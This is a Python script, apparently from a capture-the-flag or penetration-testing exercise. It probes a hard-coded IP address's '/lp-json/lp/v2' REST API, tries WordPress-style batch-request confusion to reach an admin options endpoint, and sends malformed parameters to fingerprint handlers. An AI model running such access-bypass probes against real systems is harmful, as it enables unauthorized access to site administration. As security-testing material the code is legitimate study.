# -*- coding: utf-8 -*-
import json, requests, urllib3
urllib3.disable_warnings()
B = "http://110.42.47.164:32092/lp-json/lp/v2"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0"})


def batch(reqs, label):
    r = S.post(B + "/batch", json={"requests": reqs}, timeout=30)
    print("--- %s [%s]" % (label, r.status_code))
    try:
        print(json.dumps(r.json(), ensure_ascii=False)[:1400])
    except Exception:
        print(r.text[:400])


# classic WP batch confusion: requires {} keys
cands = [
    {"requests": [{"path": "/lp-json/lp/v2/admin/options"}]},
    {"requests": {"a": {"path": "/lp-json/lp/v2/admin/options"}}},
    {"requests": [{"path": "/lp-json/lp/v2/admin/options", "method": "GET"},
                  {"path": "/lp-json/lp/v2/admin/options", "method": "GET"}]},
]
for c in cands:
    batch(c if isinstance(c, list) else c["requests"], "cand")

# check global params / validation errors to fingerprint handler names
probes = [
    "/lp-json/lp/v2/byids?ids=1,2,3",
    "/lp-json/lp/v2/byids?ids[]=1&ids[]=2",
    "/lp-json/lp/v2/search?q=a",
    "/lp-json/lp/v2/posts?omit=1",
    "/lp-json/lp/v2/archive?year=abc",
    "/lp-json/lp/v2/tags?per_page=1",
]
for p in probes:
    r = S.get(B.replace("/lp-json/lp/v2", "") + p, timeout=25)
    print("--- %s [%s] %s" % (p, r.status_code, (r.text or "")[:400].replace("\n", " ")))
